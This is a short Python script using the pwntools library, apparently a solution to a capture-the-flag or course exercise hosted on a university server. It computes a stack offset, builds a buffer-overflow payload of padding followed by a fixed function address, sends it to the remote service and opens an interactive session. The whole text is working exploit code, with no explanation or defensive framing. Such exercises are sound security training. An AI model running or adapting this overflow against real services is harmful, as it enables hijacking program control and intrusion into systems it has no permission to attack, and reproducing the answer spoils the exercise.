from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23153

s = remote(SERVER, PORT, timeout=9999)

offset = 0xffffcf8c - 0xffffcf6c

function_address = 0x80486f1

payload = b'A' * offset + p32(function_address)

s.sendline(payload)

s.interactive()